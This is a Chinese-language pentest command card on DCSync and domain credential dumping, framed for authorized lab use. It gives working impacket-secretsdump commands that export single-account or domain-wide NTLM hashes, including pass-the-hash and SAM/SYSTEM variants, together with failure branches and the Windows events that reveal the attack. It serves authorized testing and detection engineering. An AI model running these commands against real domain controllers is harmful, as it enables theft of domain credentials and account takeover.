# DCSync 与域凭据导出命令（R-WIN-21）

- 服务：Active Directory 复制接口（DRSUAPI）与域控凭据数据库导出 ｜ 端口：135/tcp（RPC 端点映射）、445/tcp（SMB）、389/636/tcp（LDAP/LDAPS）、88/tcp+udp（Kerberos） ｜ 动作：检查复制权限、执行 DCSync 或 secretsdump 导出域凭据、核对导出结果与影响范围 ｜ 工具：`impacket-secretsdump`、`impacket-dacledit`、`Get-ADUser`（检查复制权限）、`repadmin.exe`（只读检查） ｜ 适用系统与版本：Kali Linux Impacket v0.13.1；Windows 10/11/Server 内置 `repadmin.exe`/PowerShell ActiveDirectory；OpenLDAP `ldapsearch` 2.6.14 ｜ 前提：仅限书面授权的域控安全测试；执行 DCSync 需要具备目录复制权限的测试账户或经授权验证的权限配置；目标域控可达 ｜ 占位符：`<DC>`、`<DOMAIN>`、`<USER>`、`<PASSWORD>`、`<NTHASH>`、`<TARGET_USER>`、`<OUTPUT_FILE>`、`<OBJECT_DN>`、`<PRINCIPAL>`、`<CCACHE_FILE>` ｜ 证据状态：文档核对

## 复制权限与对象权限核对

`impacket-dacledit '<DOMAIN>/<USER>:<PASSWORD>' -dc-ip <DC> -target-dn '<OBJECT_DN>' -principal '<PRINCIPAL>' -action read`
条件：已获授权域测试范围，需要只读核对目标对象上是否存在 `DCSync` 相关 ACE 时使用。
作用：从 LDAP 读取对象 DACL 并匹配指定主体；只读动作不修改权限。
`Get-ADUser -Identity <TARGET_USER> -Properties MemberOf,Description,adminCount`
条件：需要核对测试账户的组成员和受保护对象标记时使用。
作用：确认账户是否属于高权限组或具备复制/服务管理相关权限；非域主机执行会失败。
`repadmin /showrepl <DC>`
条件：已获授权且本机安装 RSAT 远程服务工具，需要只读查看目录复制拓扑状态时使用。
作用：显示域控复制伙伴和失败状态，用于区分正常复制与 DCSync 相关异常。

## Impacket secretsdump 导出测试

`impacket-secretsdump '<DOMAIN>/<USER>:<PASSWORD>@<DC>' -just-dc-user <TARGET_USER> -outputfile <OUTPUT_FILE>`
条件：已获书面授权，测试账户具备目录复制权限，只需要导出指定测试账户域凭据时使用。
作用：通过 DRSUAPI 查询指定账户的域凭据并写入输出文件；应限制 `<TARGET_USER>` 和导出目录范围。
`impacket-secretsdump '<DOMAIN>/<USER>:<PASSWORD>@<DC>' -just-dc -outputfile <OUTPUT_FILE>`
条件：已获书面授权且需要评估域级复制权限影响时使用。
作用：通过 DCSync 导出域内账户哈希；影响范围大，必须在隔离授权靶场执行并保护输出文件。
`impacket-secretsdump '<DOMAIN>/<USER>@<DC>' -hashes :<NTHASH> -just-dc-user <TARGET_USER> -outputfile <OUTPUT_FILE>`
条件：已取得测试账户有效 NTLM 哈希且授权验证哈希认证下的复制行为时使用。
作用：使用哈希认证执行单账户导出；认证失败与权限不足需分别记录。
`impacket-secretsdump '<DOMAIN>/<USER>:<PASSWORD>@<DC>' -sam -system -outputfile <OUTPUT_FILE>`
条件：已获授权并需要在测试主机验证本地 SAM/系统密钥导出路径时使用。
作用：通过 SMB/服务方式读取本地 SAM 与 SYSTEM 配置；目标应是授权测试主机。
`impacket-secretsdump '<DOMAIN>/<USER>:<PASSWORD>@<DC>' -just-dc-ntlm -user-status -outputfile <OUTPUT_FILE>`
条件：已获授权并只需要 NT 哈希与账户状态字段时使用。
作用：输出 NTLM 哈希、账户启用/禁用等状态；日志中不得保存明文口令或完整哈希。

## 本地凭据与证据保护

`export KRB5CCNAME=<CCACHE_FILE>`
条件：已取得授权测试票据，需要在后续 Impacket 工具中复用 ccache 时使用。
作用：设置 Kerberos 票据缓存路径，避免重复输入口令；会话结束后清理临时文件。
`icacls '<OUTPUT_FILE>' /inheritance:r /grant:r "$env:USERNAME:(R,W)"`
条件：导出测试结果文件位于 Windows 终端，需要限制文件读取范围时使用。
作用：去除继承权限并仅保留当前用户读写权限；处理完证据后按留存策略删除。
`Get-ChildItem -Path '<OUTPUT_FILE>*' | Remove-Item -Force -ErrorAction SilentlyContinue`
条件：授权测试已经完成、证据已安全归档且需要清理临时导出文件时使用。
作用：删除测试产生的本地输出切片；执行前确认路径仅指向本次导出的临时文件。

## 本机测量与判读说明

本机 WSL Kali 已核对 Impacket v0.13.1 `secretsdump.py -h`：支持 `-just-dc-user`、`-just-dc`、`-just-dc-ntlm`、`-sam`、`-system`、`-ntds`、`-outputfile`、`-use-vss`、`-use-keylist` 等参数，以及 NTLM/哈希/Kerberos 认证选项；`impacket-dacledit -h` 已核对 `-action read`。本机没有域控，未执行实际 DCSync 或凭据导出；本卡证据按文档核对，所有导出命令仅在离线的书面授权 AD 靶场运行，并严格限制输出范围与留存。

## 预期输出与失败分支

- `rpc_s_access_denied`、`STATUS_ACCESS_DENIED` 或 `Access is denied`：测试账户没有目录复制权限，或 ACL/防火墙阻断 DRSUAPI；不要尝试绕过授权边界。
- `DRSUAPI` 连接超时或 `rpc_s_server_unavailable`：135/tcp、动态 RPC 端口或 445/tcp 不可达；核对域控 RPC 防火墙与端点映射。
- `[-] Could not find the domain controller`：`<DC>` 不可达、DNS 解析失败或 Kerberos/NTLM 认证目标不匹配。
- `[-] Kerberos SessionError: KDC_ERR_...`：KDC 时间偏差、票据主体错误、SPN 不匹配或预认证失败；核对 `<DOMAIN>` 和票据。
- `[-] Export not supported` 或 SAM/System 导出失败：远程注册表服务不可用、权限不足或目标已保护；不要据此外推不存在漏洞。
- 输出文件为空或仅含头部：权限范围限制、指定账户不存在或导出被本地安全策略拦截；核对过滤参数并保留失败分支证据。

## 对应检测观测

- 目录复制：域控上的 4662（`Replicating Directory Changes`、`Replicating Directory Changes All` 访问掩码）、DRSUAPI 调用与高权限账户异常复制；Windows 日志中复制相关事件需与正常 DC 复制基线比较。
- 账户与权限：4624/4625、4768/4769/4771、5136（ACL/DACL 修改）、4670（权限更改）以及 `adminCount`/敏感组成员变化；DCSync 常伴随拥有复制权限的异常主体。
- 网络与端点：135/tcp、445/tcp、动态 RPC 端口连接；`secretsdump.py`/`ntdsutil`/`repadmin` 进程、临时导出文件与 PowerShell 脚本块日志；EDR 对 LSASS/DRSUAPI 异常访问和大量账户对象读取。
- 导出后续：若导出凭据被用于登录其他系统，关注跨主机 4624/4625、Kerberos 票据请求类型变化及异常时间窗内的横向访问。

## 来源与许可

- Impacket v0.13.1（Kali Linux 本机安装）：`secretsdump.py -h`、`dacledit.py -h` 输出核对（2026-12-23）；DCSync 机制参考 Impacket 文档与 Microsoft Active Directory 目录复制资料。
- Microsoft Active Directory `repadmin`、`Get-ADUser`、`DCSync` 与目录服务访问审计事件文档；非域主机 PowerShell 错误分支已核对。
- 本卡不含真实域凭据、导出哈希或主机名；实际验证必须在离线、书面授权的 AD 靶场执行。
- 相关导航：[Windows 横向命令卡](README.md) ｜ [ACL 查询](ACL查询.md) ｜ [Kerberos 攻击命令](Kerberos攻击命令.md) ｜ [横向检测映射](../../检测映射.md) ｜ [Windows 日志分析](../../../../../检测响应/Windows日志分析/README.md) ｜ [RED-HANDOFF](../../../../../../RED-HANDOFF.md)
- 许可：Impacket 按其 BSD 风格许可；Microsoft 文档按 CC BY 4.0；本卡仅用于已授权测试与防御验证。
